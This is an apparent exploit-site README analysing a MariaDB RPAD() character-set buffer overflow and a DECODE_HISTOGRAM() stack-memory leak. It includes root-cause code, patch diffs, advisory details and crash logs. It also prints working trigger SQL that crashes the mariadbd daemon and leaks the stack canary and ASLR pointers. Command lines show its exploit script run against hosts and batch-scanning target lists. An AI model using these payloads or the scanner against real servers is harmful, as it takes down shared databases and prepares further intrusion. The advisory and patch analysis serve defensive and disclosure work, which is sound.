<div align="center"><a href="https://1dayexploit.com"><img src="https://1dayexploit.com/assets/Logo-PNG.png" alt="1dayexploit" width="120" /></a></div>

![CVE](https://img.shields.io/badge/CVE-pending-lightgrey)
![GHSA](https://img.shields.io/badge/GHSA-5f8v--c933--4pq5-red)
![CVSS](https://img.shields.io/badge/CVSS-9.9_Critical-red)
![CWE](https://img.shields.io/badge/CWE-121-orange)
![PoC](https://img.shields.io/badge/PoC-available-brightgreen)

# Breaking MariaDB With a Single Login: A 23-Year-Old RPAD() Character-Set Buffer Overflow - PoC & Analysis

MariaDB's `RPAD()` function carries a memory-corruption bug that has been in the codebase since 2003. Any account that can simply log in, with no grants on any table, can trigger an out-of-bound write that crashes the whole `mariadbd` daemon, and separately leak the stack canary and ASLR base through `DECODE_HISTOGRAM()`. Chained, the two give the primitives for post-authentication RCE. Rated CVSS 9.9 (Critical). Full proof-of-concept exploit and root-cause analysis below.

> **Full technical analysis, patch diff and vulnerable-vs-patched walkthrough:** https://1dayexploit.com/blog/mariadb-rpad-charset-overflow/

| Field | Value |
|-------|-------|
| CVE | Pending (not yet assigned) |
| Advisories | GHSA-5f8v-c933-4pq5 (RPAD, 9.9), GHSA-fjrw-ffhw-j2cm (DECODE_HISTOGRAM, 4.3) |
| MariaDB Jira | MDEV-41496, MDEV-41603 |
| CVSS | 9.9 (Critical) - `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` |
| CWE | CWE-121 (Stack-based Buffer Overflow) + CWE-562 (stack-memory disclosure) |
| Product | MariaDB Server |
| Affected | 10.11.1-10.11.19, 11.4.1-11.4.13, 11.8.1-11.8.9, 12.3.1-12.3.3, 13.0.1-13.1.1 |
| Patched | 10.11.20, 11.4.14, 11.8.10, 12.3.4, 13.1.2 |
| Class | Character-set confusion buffer overflow (post-auth DoS / RCE) |
| Auth required | Yes - login only, no table grants (PR:L) |
| Vector | Network (a normal MariaDB client connection) |
| Discovery | Tyler Waddell (brosu.dev) |

## Note on the identifier

No numeric CVE has been assigned yet (status "pending" at both advisories). The work is tracked publicly as GitHub Security Advisories **GHSA-5f8v-c933-4pq5** (the RPAD overflow) and **GHSA-fjrw-ffhw-j2cm** (the DECODE_HISTOGRAM leak), and as MariaDB Jira tickets MDEV-41496 and MDEV-41603. The CVE number will be added once assigned.

## Summary

`RPAD(str, len, pad)` right-pads a string, and the defect is a prepare-time versus execution-time character-set mismatch. `Item_func_rpad::val_str()` sizes its output buffer from the collation aggregated at PREPARE time but reads the pad argument's value and length at EXECUTION time. A user variable used as the pad can be widened to a 2-byte charset (ucs2) inside a `WHERE` clause, which is evaluated before the select list, so a buffer sized for latin1 (1 byte per character) is filled by a copy loop that writes 2 bytes per character. The loop writes about `2 * count` bytes into a `count`-byte buffer: a linear, fully attacker-controlled out-of-bound write.

The secondary bug, in `Item_func_decode_histogram::val_str()`, returns a `String` that points into a local on-stack buffer for the `JSON_HB` histogram type; the caller then serializes that dead stack frame to the client, disclosing the stack canary and saved return pointers and defeating both the stack canary and ASLR in one non-crashing query.

The flaw was discovered and responsibly disclosed by Tyler Waddell. This analysis is our independent reproduction: both primitives were proven from source as a vulnerable-vs-patched differential, and the PoC is a portable, standard-library wire-protocol client.

## Affected Versions

The RPAD defect has existed since 2003 (introducing commit `ebbc1dc13e7`), so every maintained series is affected up to the fix:

- `10.11.1` - `10.11.19` (fixed in 10.11.20)
- `11.4.1` - `11.4.13` (fixed in 11.4.14)
- `11.8.1` - `11.8.9` (fixed in 11.8.10)
- `12.3.1` - `12.3.3` (fixed in 12.3.4)
- `13.0.1` - `13.1.1` (fixed in 13.1.2)

There is no configuration workaround. The only fix is to upgrade.

## Root Cause

Both bugs live in `sql/item_strfunc.cc`.

**Primary (RPAD).** The buffer is sized with the prepare-time charset:

```c
  byte_count= count * collation.collation->mbmaxlen;   // prepare-time charset
```

but the copy loop advances by the pad's byte length while the counter decrements by its character length:

```c
  pad_byte_length= rpad->length();          // 2 bytes for one UCS-2 char
  count-= res_char_length;
  for ( ; (uint32) count > pad_char_length; count-= pad_char_length)
  {
    memcpy(to,ptr_pad,pad_byte_length);     // writes 2 bytes per loop
    to+= pad_byte_length;
  }
```

With a latin1-sized buffer (`mbmaxlen = 1`) and a ucs2 pad (2 bytes per char), the loop writes about twice as many bytes as the buffer holds. Because ucs2 carries arbitrary 16-bit units, every overflowed byte is attacker-defined.

**Secondary (DECODE_HISTOGRAM).** For the `JSON_HB` type the pre-patch code returns a `String` pointing into the function's own stack-backed buffer, which the caller renders to the client, leaking stale stack contents (canary + return pointers).

## Trigger

```sql
SET @p = _latin1'x';
SELECT RPAD(_latin1'a', 2000, @p) FROM DUAL
WHERE (@p := CONVERT(UNHEX('1337cafe') USING ucs2)) IS NOT NULL;
```

The pad must be a user variable, and the charset switch must happen in a clause evaluated before the select list (the `WHERE (@p := ...)` pattern). The information leak is a separate, non-crashing query:

```sql
SELECT HEX(CONCAT(
         DECODE_HISTOGRAM('JSON_HB', UNHEX(REPEAT('41', 80))),
         SHA2(REPEAT('z', 5000), 512)));
```

## Vulnerable vs Patched

Against MariaDB 11.4.13 (vulnerable), the leak query returned real stack memory and the PoC decoded eight live userspace pointers off the wire (a full ASLR defeat: stack, image and libc bases), then the overflow crashed the daemon:

```
leaked pointer: 0xffffa6cd9410   (stack)
leaked pointer: 0xaaaaaf947e90   (PIE image)
leaked pointer: 0xf7ff74037cc0   (libc)
... 8 pointers total

[Warning] Aborted connection ... user: 'low' ...
malloc(): invalid size (unsorted)
[ERROR] mariadbd got signal 6
```

Against MariaDB 11.4.14 (patched), the leak query returned only the clean `0x41` marker, `RPAD(count=2000)` produced a correct 2000-byte string, and the daemon kept serving.

One honest detail: on this build the corroborated crash signature was glibc heap-metadata corruption (`malloc(): invalid size`), not a `stack smashing detected` abort. The effect is the same reliable denial of service, and the `DECODE_HISTOGRAM` leak is a genuine ASLR and canary defeat. What this PoC does not do is weaponize the chain into a working shell.

## Patch

The fix snapshots the collation into a single local `CHARSET_INFO *cs` and uses it for both sizing and copying, and makes `DECODE_HISTOGRAM`'s `JSON_HB` branch evaluate into the caller-supplied buffer instead of returning the local stack buffer:

```diff
-  byte_count= count * collation.collation->mbmaxlen;
+  byte_count= count * cs->mbmaxlen;
```

```diff
+  if (type == JSON_HB)
+  {
+    res= args[1]->val_str(str);     // evaluate into the caller's buffer, not the local one
+    null_value= res == 0;
+    return res;
+  }
```

## Impact

An attacker with any valid MariaDB login and no table grants can crash the whole database server (denial of service, which on shared hosting means every tenant on the instance) and leak the stack canary and ASLR base over the network. The advisory classifies the chain as post-authentication RCE. In line with our policy on memory-corruption findings, the public analysis stops at the proven, portable boundary: a reliable DoS plus a full ASLR and canary defeat. A weaponized ROP-to-shell chain is version- and offset-specific and is not published here.

## Proof of Concept

[`exploit.py`](./exploit.py) speaks the MySQL/MariaDB wire protocol directly using only the Python standard library (no driver, no Docker), so it runs against any reachable MariaDB. It authenticates as an unprivileged account and delivers both network-observable primitives.

```bash
# Full chain against a vulnerable host (info leak + overflow crash)
python3 exploit.py --host 127.0.0.1 --port 3306 --username low --password low

# Non-destructive: prove exploitability via the info leak only, do NOT crash the server
python3 exploit.py --host 10.0.0.5 --port 3306 --username low --password low --no-overflow

# Batch scan an asset list (uses the non-destructive leak probe per host)
python3 exploit.py --list targets.txt --username low --password low --workers 20
```

Without `--no-overflow`, a successful run crashes the MariaDB daemon (loss of service until restart). Use `--no-overflow` for a non-destructive proof against production hosts.

## Credit

The vulnerability was discovered and responsibly disclosed by **Tyler Waddell** (`brosu` - https://brosu.dev/posts/mariadb-postauth-rce/), credited as the sole reporter in both GHSA advisories. The root-cause explanation follows his write-up and the MariaDB source; the reproduction, the vulnerable-versus-patched differential, and the standalone wire-protocol proof of concept are our own independent work.

---

*This analysis was produced for authorized security testing and defensive research. The PoC is intended solely for authorized testing against systems you own or have permission to test.*
